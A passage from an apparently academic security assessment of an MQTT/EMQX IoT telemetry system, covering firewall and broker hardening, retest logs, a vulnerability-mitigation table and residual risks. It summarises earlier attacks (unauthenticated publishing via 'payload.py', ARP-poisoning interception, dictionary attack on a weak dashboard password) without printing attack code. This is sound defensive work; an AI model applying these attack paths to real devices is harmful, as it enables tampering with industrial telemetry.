* Even if Gateway 1 (`gw01_forwarder`) is compromised, its credentials cannot publish telemetry under Gateway 2 (`GW02`) or Gateway 3 (`GW03`).
* Field devices or external attackers cannot publish to any `enviromesh/gateway/+` topics.
* The catch-all `{deny, all, all, ["#"]}` rule ensures that any unlisted topic or unauthorized action is blocked by default (Default Deny posture).

### 7.3 Restricting Maximum Connections

To protect the broker against connection exhaustion Denial-of-Service attacks (CWE-770), the maximum concurrent client connections on listener `listeners.tcp.default` was bounded to 1024.

![Figure 7.3 – Listener configuration in emqx.conf enforcing max_connections = 1024.](./screenshots/max-connection.png)

*Figure 7.3 – Broker listener definition specifying `max_connections = 1024`.*

```hocon
listeners.tcp.default {
  bind = "0.0.0.0:1883"
  max_connections = 1024
}
```

* **Rationale:** Each open TCP connection allocates file descriptors and Erlang actor processes within the BEAM virtual machine. While production enterprise servers running EMQX can handle millions of connections, embedded edge devices (Raspberry Pi 2/3/4) have strict RAM limits (1 GB - 4 GB). Bounding connections to 1024 prevents an unauthenticated client from spawning tens of thousands of idle connections and driving the host into an Out-of-Memory (OOM) kernel panic.
* **Context:** A value of 1024 is an experimental parameter tuned for laboratory hardware, not a universal production recommendation.

### 7.4 Client Keep-Alive Configuration

Connection health and rapid detection of half-open TCP sockets are governed by the MQTT Keep-Alive parameter.

![Figure 7.4 – Source code of mqtt_subscriber.py configuring keepalive=60 on connect.](./screenshots/keep-live.png)

*Figure 7.4 – Paho-MQTT client connection invocation enforcing `keepalive=60`.*

```python
def connect(self):
    """Connect to the MQTT broker."""
    self.client.connect(self.host, self.port, keepalive=60)
```

* **Mechanism:** The client guarantees that no more than 60 seconds will elapse between control packets. If no application telemetry is queued, the client transmits an empty `PINGREQ` packet. If the broker does not receive a message or `PINGREQ` within $1.5 \times \text{keepalive}$ (90 seconds), it forcibly terminates the TCP session and clears connection state.
* **Scope Verification:** This parameter is configured **client-side** in the Python client runtime. On the broker side, EMQX supports `zone.default.max_keepalive` to enforce a ceiling if rogue clients request excessively large keep-alive windows (e.g., 65,535 seconds).

### 7.5 Linux Host Firewall Hardening: Connection Rate Limiting via iptables

To defend the underlying host against TCP SYN floods and rapid connection attempts, Linux kernel packet filtering was configured via `iptables`:

```bash
# Rule 1: Accept new connections within rate limit
sudo iptables -A INPUT -p tcp --dport 1883 \
  -m conntrack --ctstate NEW \
  -m hashlimit \
  --hashlimit-name mqtt_limit \
  --hashlimit 10/minute \
  --hashlimit-burst 20 \
  --hashlimit-mode srcip \
  -j ACCEPT

# Rule 2: Drop any new connections exceeding the rate limit
sudo iptables -A INPUT -p tcp --dport 1883 \
  -m conntrack --ctstate NEW -j DROP
```

#### Detailed Technical Review & Critical Flaws in the Experimental Rules:
While conceptually sound, a rigorous cybersecurity review identifies four critical issues with applying these exact rules in a modern Linux container host:

1. **The Docker iptables Bypass Vulnerability:**
   Docker automatically manipulates `iptables` by creating `DOCKER` chains in the `nat` and `filter` tables. When a container port is published via `-p 1883:1883`, Docker routes incoming packets directly through the `PREROUTING` and `FORWARD` chains, **completely bypassing the host's `INPUT` chain**! Therefore, adding rules to `INPUT` has **zero effect** on traffic destined for containerized EMQX unless rules are explicitly inserted into the `DOCKER-USER` chain.
   *Corrected Docker-compatible rule:*
   ```bash
   sudo iptables -I DOCKER-USER -p tcp --dport 1883 \
     -m conntrack --ctstate NEW \
     -m hashlimit \
     --hashlimit-name mqtt_limit \
     --hashlimit 10/minute \
     --hashlimit-burst 20 \
     --hashlimit-mode srcip \
     -j ACCEPT

   sudo iptables -A DOCKER-USER -p tcp --dport 1883 \
     -m conntrack --ctstate NEW -j DROP
   ```

2. **Absence of Loopback and Established Connection Allow Rules:**
   If the `INPUT` chain policy is set to `DROP`, appending raw drop rules without first guaranteeing `iptables -A INPUT -i lo -j ACCEPT` and `iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT` risks breaking local inter-process communication and terminating legitimate established connections.

3. **Layer 4 TCP Rate Limiting vs. Layer 7 MQTT Flooding:**
   The `hashlimit` module counts **new TCP handshakes** (`--ctstate NEW`). It limits how frequently a client can connect. However, an attacker who establishes a **single** legitimate TCP connection can pump 5,000 MQTT `PUBLISH` packets per second across that single socket. Network-layer rate limiting must be augmented by broker-layer message throttling (`max_message_rate` in EMQX).

4. **Rule Persistence:**
   Raw `iptables` commands modify kernel memory dynamically and are lost upon host reboot. To ensure persistence, rules must be saved via `netfilter-persistent save` (Debian/Ubuntu) or migrated to `nftables` configurations in `/etc/nftables.conf`.

---

## Chapter 8: Experimental Verification & Re-Testing Results

### 8.1 Re-Testing Unauthorized Publishing with Authentication Enabled

With password-based authentication activated and anonymous access strictly disabled, the attack script `payload.py` was executed again from Kali Linux (`192.168.236.40`) without supplying credentials.

The EMQX broker log captured the connection attempt and immediately rejected the client:

![Figure 8.1 – EMQX broker logs capturing authentication rejection of the unauthorized Kali Linux client.](./screenshots/cant-publish-with-enabled.png)
*Figure 8.1 – Broker console log: `[warning] tag: AUTHN, clientid: ihAR4CJPjN3eemaU, msg: authentication_failure, peername: 192.168.236.40:41909, reason: bad_username_or_password`.*

#### Empirical Verification Details:
* **Attacker IP & Port:** `192.168.236.40:41909` (Identical to the Kali workstation verified in Chapter 3).
* **Broker Action:** Broker emitted `AUTHN` tag warning `authentication_failure`.
* **Reason Code:** `bad_username_or_password`.
* **Result:** The unauthenticated client was forcibly disconnected during the MQTT `CONNECT` phase before any `PUBLISH` packet could be submitted to the broker routing engine.

### 8.2 Verification of Legitimate Gateway Ingestion

To confirm that defensive hardening did not disrupt normal operations, legitimate gateway forwarders configured with valid credentials (`gw_forwarder`, `gw01_forwarder`, `gw02_forwarder`) resumed telemetry transmission:

![Figure 8.2 – Core backend logs confirming uninterrupted ingestion of authenticated telemetry from legitimate gateways.](./screenshots/receivedtelemetryfromattacker.png)
*Figure 8.2 – Backend subscriber log output verifying seamless reception and processing of telemetry from authenticated gateways.*

Legitimate telemetry packets for device `G11` arriving on `enviromesh/gateway/GW02/telemetry` were successfully received, verified by `telemetry_validator.py`, and written to TimescaleDB.

---

## Chapter 9: Comparative Analysis, Findings, and Residual Risk Matrix

### 9.1 Vulnerability and Mitigation Comparison Table

Table 9.1 synthesizes the empirical results obtained across all attack and defense phases of the assessment.

| Security Aspect                      | Initial Vulnerable Configuration                                         | Observed Attack Impact                                                    | Implemented Security Measure                                                           | Retest Verification Result                                                              |
| :----------------------------------- | :----------------------------------------------------------------------- | :------------------------------------------------------------------------ | :------------------------------------------------------------------------------------- | :-------------------------------------------------------------------------------------- |
| **MQTT Client Authentication**       | Anonymous connections allowed; Built-in DB disabled                      | Kali Linux connected without credentials and published forged data        | Enforced password-based authentication via bcrypt user store                           | **Verified Defended:** Connection rejected (`bad_username_or_password`, Fig 8.1)        |
| **Topic Authorization (ACLs)**       | Default allow-all policy; No per-client publish restrictions             | Attacker spoofed arbitrary gateways (`GW02`, `GW05`) and devices (`G11`)  | Strict per-gateway ACLs in `acl.conf` with default catch-all `{deny, all, all, ["#"]}` | **Verified Defended:** Unauthorized topics dropped by broker ACL engine                 |
| **Data Confidentiality (Transport)** | Plaintext TCP on port 1883                                               | Full telemetry JSON decoded via ARP poisoning in Wireshark/Ettercap       | TLS 1.3 listener on port 8883 with X.509 certificates                                  | **Verified Defended:** Plaintext interception eliminated on TLS port                    |
| **Device & Gateway Identity**        | Identifiers (`device_id`, `gateway_id`) taken directly from JSON payload | Attacker forged `HACKED-BY-KALI` and `G11` without physical sensor access | Broker enforces username/client ID matching; TLS client certs                          | **Partially Defended:** Broker-level identity secured; end-to-end device crypto pending |
| **Dashboard Authentication**         | Weak custom password (`admin123`) on port 18083; No lockout              | Broken via automated Python dictionary attack in under 2 seconds          | High-entropy password, binding dashboard to `127.0.0.1` / SSH tunnel                   | **Verified Defended:** Remote brute-force path eliminated by localhost binding          |
| **Connection Concurrency**           | Default unlimited connection allocation                                  | Potential resource exhaustion (CWE-770) leading to Erlang VM crash        | Bounded `max_connections = 1024` on listener                                           | **Verified Implemented:** Hard ceiling enforced by EMQX listener                        |
| **Client Keep-Alive**                | Unmanaged client-side timing                                             | Zombie sockets consume file descriptors                                   | Configured `keepalive=60` in client; broker drops dead sessions                        | **Verified Implemented:** Socket cleanup confirmed within 90 seconds                    |
| **Network Rate Limiting**            | Open TCP port 1883 with no packet throttling                             | Susceptible to rapid TCP SYN flooding and dictionary attempts             | Linux `iptables` with `hashlimit` module (10/min, burst 20)                            | **Partially Defended:** Host-level limits active; must use `DOCKER-USER` chain          |
| **Telemetry Range Validation**       | Basic numerical ranges ($T \in [-40, 85]$)                               | Rejects $150$ °C, but accepts plausible forged values ($45$ °C)           | Range validation retained as baseline filter                                           | **Remaining Limitation:** Cannot verify authenticity of in-range false data             |

### 9.2 Residual Risks and Architectural Limitations

Despite successful hardening of the broker and transport layers, several residual security risks remain:
1. **Lack of Hardware Root of Trust on Sensor Nodes:**
   ESP32 field nodes transmit readings over RF (LoRa 433 MHz) or local Wi-Fi without asymmetric digital signatures (e.g., ECDSA) or hardware secure elements (e.g., ATECC608A). An attacker with physical access to a sensor node can extract firmware keys or simulate RF packets over the air.
2. **Timestamp Manipulation and Replay Vulnerability:**
   `database_writer.py` accepts historical timestamps supplied in the payload. While deduplication (`processed_messages`) stops identical `message_id` replays, an attacker who generates new UUIDs can still inject historically false data unless the backend enforces a maximum clock-drift window (e.g., $\Delta t \le \pm 300$ seconds).
3. **Internal Network Visibility of Unencrypted LoRa Ingress:**
   Edge gateways receive unencrypted raw LoRa packets over SPI before normalizing them into JSON. Compromise of the gateway OS (RPi 1) exposes the entire local sensor fleet.

### 9.3 Future Security Implementations

To address the residual architectural risks identified during this assessment, four defense-in-depth countermeasures are planned for production integration:

1. **Mutual TLS (mTLS) with Hardware-Anchored Certificates:**
   * Transition gateway authentication from shared static credentials to client X.509 certificates signed by a private EnviroMesh Root CA.
   * Enable strict peer verification on EMQX (`ssl_options.verify = verify_peer`, `fail_if_no_peer_cert = true`).
   * Anchor private keys to hardware security modules (e.g., ATECC608A Cryptographic Co-processor or TPM 2.0) on the Raspberry Pi gateways, preventing key extraction even under physical host compromise.

2. **Container-Aware Packet Filtering via the `DOCKER-USER` Chain:**
   * Formalize Linux host firewall filtering by inserting connection-rate limiting directly into Docker's designated filtering chain (`DOCKER-USER`).
   * Combine Layer 4 TCP connection caps with broker-level message-rate throttling (`max_message_rate = 50/s` per client in EMQX) to eliminate socket-level flooding attacks.

3. **Cryptographic Device Identity & Monotonic Timestamp Windows:**
   * Extend firmware on sensor nodes (ESP32) to generate an Ed25519 or HMAC-SHA256 signature for each sensor payload before transmission.
   * Update backend ingestion (`telemetry_validator.py`) to enforce a strict temporal validity window:
     $$\Delta t = |t_{\text{payload}} - t_{\text{server}}| \le 120\text{ seconds}$$
     Any packet containing a backdated timestamp (such as the injected `1999-01-01` record) will be rejected automatically before database interaction.

4. **RF Physical Layer Hardening for LoRa Sensor Nodes:**
   * Implement AES-128-CTR payload encryption with rolling monotonic frame counters at the microcontroller driver layer.
   * Mitigate over-the-air sniffing and replay of raw 433 MHz LoRa transmissions across the physical industrial environment.

---

### 9.4 Future Experiments & Missing Evidence

To empirically evaluate the planned security implementations and resolve existing evidentiary gaps, the following experimental roadmap is established:

| Experiment Code    | Target Security Mechanism             | Evaluation Objective & Method                                                                                                                          | Primary Tools                       | Expected Validation Criteria                                                                                                      |
| :----------------- | :------------------------------------ | :----------------------------------------------------------------------------------------------------------------------------------------------------- | :---------------------------------- | :-------------------------------------------------------------------------------------------------------------------------------- |
| **Experiment M.1** | Mutual TLS (mTLS) Client Verification | Validate that an attacker possessing valid username/password credentials cannot connect without an X.509 client certificate issued by the internal CA. | `paho-mqtt`, OpenSSL, EMQX Core     | Broker terminates TLS handshake during Certificate Request; returns SSL alert `certificate_required`.                             |
| **Experiment M.2** | `DOCKER-USER` Packet Throttling       | Evaluate host firewall mitigation against container-targeted TCP connection exhaustion and dictionary floods.                                          | `hping3`, `iptables`, `conntrack`   | Packet capture confirms TCP SYN drop rate at exactly 10 connections/minute per source IP at the container bridge.                 |
| **Experiment M.3** | Application Clock-Drift Validation    | Assess backend rejection of artificially skewed or backdated historical timestamps.                                                                    | Python injection suite, TimescaleDB | Payloads with $\Delta t > 120\text{s}$ dropped with warning `Timestamp out of acceptable window`; TimescaleDB remains unpolluted. |
| **Experiment M.4** | LoRa RF Spectrum Capture & Replay     | Test physical-layer resilience against over-the-air signal eavesdropping and replay attacks.                                                           | HackRF One, GNU Radio, RTL-SDR      | Gateway driver rejects replayed RF frames due to duplicate frame counters and failed cryptographic MIC check.                     |

---

## Chapter 10: Academic References & Bibliography

1. **OASIS Standard:** Banks, A., & Gupta, R. (2014). *MQTT Version 3.1.1 Specification*. OASIS Standard. URL: `http://docs.oasis-open.org/mqtt/mqtt/v3.1.1/os/mqtt-v3.1.1-os.html`.
2. **OASIS Standard:** Banks, A., Briggs, E., Borgendale, K., & Gupta, R. (2019). *MQTT Version 5.0 Specification*. OASIS Standard. URL: `https://docs.oasis-open.org/mqtt/mqtt/v5.0/mqtt-v5.0.html`.
3. **EMQX Documentation:** EMQ Technologies Co., Ltd. (2024). *EMQX 5.8 User Guide: Authentication, Authorization, and TLS Configuration*. URL: `https://docs.emqx.com/en/emqx/v5.8/`.
4. **Internet Engineering Task Force (IETF):** Plummer, D. C. (1982). *RFC 826: An Ethernet Address Resolution Protocol*. IETF Network Working Group.
5. **Internet Engineering Task Force (IETF):** Rescorla, E. (2018). *RFC 8446: The Transport Layer Security (TLS) Protocol Version 1.3*. IETF.
6. **OWASP Foundation:** *OWASP Internet of Things Top 10 (2018/2023)*. Open Web Application Security Project. URL: `https://owasp.org/www-project-internet-of-things/`.
7. **MITRE ATT&CK for Enterprise & ICS:**
   * Technique T1557: *Adversary-in-the-Middle (AiTM)*.
   * Technique T1078: *Valid Accounts (Default & Weak Credentials)*.
   * Technique T1565: *Data Manipulation (Stored Data & Transmitted Telemetry)*.
8. **Common Weakness Enumeration (CWE):**
   * CWE-287: *Improper Authentication*.
   * CWE-306: *Missing Authentication for Critical Function*.
   * CWE-319: *Cleartext Transmission of Sensitive Information*.
   * CWE-770: *Allocation of Resources Without Limits or Throttling*.
9. **Docker Inc.:** *Docker and iptables Packet Filtering Architecture*. Docker Documentation. URL: `https://docs.docker.com/network/packet-filtering-firewalls/`.
10. **Eclipse Foundation:** *Eclipse Paho MQTT Python Client Documentation*. URL: `https://eclipse.dev/paho/index.php?page=clients/python/index.php`.
